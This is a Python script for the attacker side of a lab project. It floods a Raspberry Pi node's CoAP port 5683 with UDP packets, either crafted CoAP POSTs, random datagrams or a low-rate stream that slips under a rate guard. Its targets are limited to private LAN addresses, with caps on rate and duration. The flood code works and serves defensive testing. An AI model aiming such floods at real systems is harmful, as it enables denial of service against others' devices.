"""Mehfooz Cargo - attacker side, terminal version (runs on the laptop).

Sends real UDP packets at the truck node's CoAP port (5683) and prints what it sends.
The web attack console (attack_console.py) imports make_packet() and send() from this
file, so the terminal and the web version run exactly the same attack code.

Our own devices only: refuses any target that is not a private LAN IPv4 address,
max 5000 packets/s, max 60 s per run.

Usage (from the repo root):
  .venv\\Scripts\\python attacker\\flood.py --mode coap_flood --rate 2000 --seconds 10
  .venv\\Scripts\\python attacker\\flood.py --mode low_rate
  .venv\\Scripts\\python attacker\\flood.py --mode single

Modes:
  coap_flood  valid CoAP CON POST /cmd packets, no OSCORE, random message ID + token
  udp_flood   random 200-byte datagrams, not CoAP at all
  low_rate    10 CoAP packets/s, under the guard's limit (shows what a fixed rule misses)
  single      one CoAP packet, what a normal request looks like
"""
import argparse
import ipaddress
import os
import socket
import sys
import time

PI_UDP = 5683
MAX_PPS, MAX_S = 5000, 60
DEFAULT_RATE = {"coap_flood": 2000, "udp_flood": 2000, "low_rate": 10, "single": 1}

if os.name == "nt":
    os.system("")          # turn on ANSI colours in the Windows console
RED, YEL, GRN, DIM, BOLD, END = "\033[91m", "\033[93m", "\033[92m", "\033[2m", "\033[1m", "\033[0m"


# ---- what each packet looks like on the wire --------------------------------------------
def make_packet(mode, n):
    if mode == "udp_flood":
        return bytes([0xEE]) + os.urandom(199)               # first byte: not CoAP version 1
    mid, token = n & 0xFFFF, os.urandom(4)
    header = bytes([0x44, 0x02]) + mid.to_bytes(2, "big")    # ver 1, CON, TKL 4 | code 0.02 POST | message ID
    uri_path = bytes([0xB3]) + b"cmd"                        # option 11 Uri-Path, 3 bytes
    return header + token + uri_path + b"\xff" + os.urandom(24)  # payload marker + 24 B junk


def send(target, mode, pps, seconds, on_packet=None, stop=None):
    """Send `pps` packets per second for `seconds`. Calls on_packet(n, pkt) after each send."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    if mode == "single":
        pps, seconds = 1, 0.5
    t0, n = time.perf_counter(), 0
    while not (stop and stop.is_set()) and time.perf_counter() - t0 < seconds:
        due = max(1, int((time.perf_counter() - t0) * pps))  # how many packets should be out by now
        while n < due:
            pkt = make_packet(mode, n)
            try:
                s.sendto(pkt, (target, PI_UDP))              # real UDP datagram to the Pi
            except OSError:
                pass
            n += 1
            if on_packet:
                on_packet(n, pkt)
        if mode == "single":
            break
        time.sleep(0.002)
    return n
# --------------------------------------------------------------------------------------------


def resolve_private(host):
    ip = socket.gethostbyname(host)
    a = ipaddress.ip_address(ip)
    if not (a.version == 4 and a.is_private and not a.is_loopback):
        raise SystemExit(f"refusing target {host} = {ip}: only our own LAN devices (private IPv4)")
    return ip


def describe(pkt):
    if pkt[0] >> 6 != 1:
        return f"{RED}not CoAP{END} (first byte {pkt[0]:02x} = version {pkt[0] >> 6})"
    mid = int.from_bytes(pkt[2:4], "big")
    return f"CoAP CON POST /cmd mid={mid:<5} token={pkt[4:8].hex()}"


def main():
    ap = argparse.ArgumentParser(description="Mehfooz Cargo attacker (terminal)")
    ap.add_argument("--pi", default="mehfooz-node.local", help="Pi host name or LAN IP")
    ap.add_argument("--mode", choices=list(DEFAULT_RATE), default="coap_flood")
    ap.add_argument("--rate", type=int, help="packets per second")
    ap.add_argument("--seconds", type=float, default=10)
    args = ap.parse_args()
    target = resolve_private(args.pi)
    pps = max(1, min(MAX_PPS, args.rate or DEFAULT_RATE[args.mode]))
    seconds = max(0.5, min(MAX_S, args.seconds))

    print(f"{BOLD}{RED}== Mehfooz Cargo attacker (laptop) =={END}")
    print(f"target   {target}:{PI_UDP}  ({args.pi})")
    print(f"attack   {args.mode}   " + ("1 packet" if args.mode == "single" else f"rate {pps} pkt/s   for {seconds:g} s"))
    print(f"{DIM}print    every packet when slow; when flooding: first 10, then 1 in {max(1, pps // 4)}, plus a line per second{END}\n")

    t0 = time.perf_counter()
    last = {"t": t0, "n": 0, "bytes": 0}
    every = 1 if pps <= 20 else max(1, pps // 4)

    def on_packet(n, pkt):
        last["bytes"] += len(pkt)
        now = time.perf_counter()
        if n <= 10 or n % every == 0:
            ts = time.strftime("%H:%M:%S") + f".{int((time.time() % 1) * 1000):03d}"
            print(f"{DIM}[{ts}]{END} {RED}TX{END} #{n:<6} {len(pkt):>3} B  {pkt[:12].hex(' ')} ..  {describe(pkt)}")
        if now - last["t"] >= 1.0:
            rate = (n - last["n"]) / (now - last["t"])
            print(f"{YEL}[{time.strftime('%H:%M:%S')}] STAT sent {rate:7.0f} pkt/s   total {n:>7}   {last['bytes'] / 1e6:.2f} MB{END}")
            last.update(t=now, n=n)

    try:
        n = send(target, args.mode, pps, seconds, on_packet)
    except KeyboardInterrupt:
        print("\nstopped by user"); return
    dt = time.perf_counter() - t0
    print(f"\n{BOLD}done: {n} packets, {last['bytes'] / 1e6:.2f} MB in {dt:.1f} s ({n / dt:.0f} pkt/s average){END}")
    print(f"{DIM}now look at the Pi terminal: how many reached guard.py, how many the kernel dropped{END}")


if __name__ == "__main__":
    main()
